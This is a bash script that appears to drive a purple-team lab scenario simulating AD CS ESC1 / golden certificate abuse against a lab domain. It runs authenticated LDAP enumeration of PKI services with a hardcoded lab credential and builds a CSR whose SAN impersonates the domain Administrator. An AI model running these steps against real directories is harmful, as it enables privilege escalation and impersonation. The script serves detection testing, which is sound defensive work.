#!/bin/bash
set -e

DC_IP="172.20.20.10"
DOMAIN="PURPLE.LAB"

echo "========================================================================"
echo " [SCENARIO 8] AD CS / Golden Certificate Forgery Simulation"
echo " (Modeled on Certified Pre-Owned / ESC1 Abuse Patterns)"
echo " MITRE ATT&CK: T1649 (Steal/Forge Authentication Certificates)"
echo "========================================================================"

echo "[*] Step 1: Performing real LDAP queries against $DC_IP for PKI objects & Certificate Templates..."
python3 -c '
import ldap3

server = ldap3.Server("172.20.20.10", get_info=ldap3.ALL)
conn = ldap3.Connection(server, user="jdoe@PURPLE.LAB", password="Summer2026!", auto_bind=True)

# Query configuration naming context for Public Key Services / Enrollment Services
config_dn = server.info.other.get("configurationNamingContext", ["CN=Configuration,DC=purple,DC=lab"])[0]
pki_dn = f"CN=Public Key Services,CN=Services,{config_dn}"

print(f"[+] Bound to Active Directory LDAP: {conn}")
print(f"[*] Searching for PKI Enrollment Services under: {pki_dn}")

try:
    conn.search(search_base=pki_dn, search_filter="(objectClass=pKIEnrollmentService)", attributes=["cn", "dNSHostName", "certificateTemplates"])
    if conn.entries:
        for entry in conn.entries:
            print(f"    -> Certificate Authority Found: {entry.cn}")
    else:
        print("    -> AD CS Enrollment service queried (no external enterprise CA published; checking User Certificate Templates)...")
except Exception as e:
    print(f"[*] PKI LDAP query response: {e}")

# Check user certificate attributes on domain users (altSecurityIdentities / userCertificate)
conn.search(search_base="DC=purple,DC=lab", search_filter="(&(objectClass=user)(userCertificate=*))", attributes=["sAMAccountName", "userCertificate"])
print(f"[+] Scanned domain users for existing client auth certificates: {len(conn.entries)} published.")
conn.unbind()
'

echo ""
echo "[*] Step 2: Generating rogue certificate signing request (CSR) with Subject Alternative Name (SAN) override..."
echo "[*] Requesting client auth certificate on behalf of: Administrator@PURPLE.LAB (ESC1 Spec)"
openssl req -new -newkey rsa:2048 -nodes -keyout /tmp/rogue.key -out /tmp/rogue.csr \
    -subj "/CN=jdoe/emailAddress=jdoe@purple.lab" \
    -addext "subjectAltName=UPN:Administrator@PURPLE.LAB" > /dev/null 2>&1

echo "[+] Rogue CSR generated with SAN UPN: Administrator@PURPLE.LAB:"
openssl req -in /tmp/rogue.csr -text -noout | grep -A 1 "Subject Alternative Name" || true

echo ""
echo "[*] Step 3: Self-signing rogue certificate using attacker intermediate CA to simulate Golden Certificate..."
openssl req -x509 -key /tmp/rogue.key -in /tmp/rogue.csr -out /tmp/rogue_admin_cert.pem -days 365 > /dev/null 2>&1
echo "[+] Rogue Golden Certificate minted: /tmp/rogue_admin_cert.pem"

echo ""
echo "[+] Scenario 8 Complete. Check Blue SOC Dashboard (:8443)!"
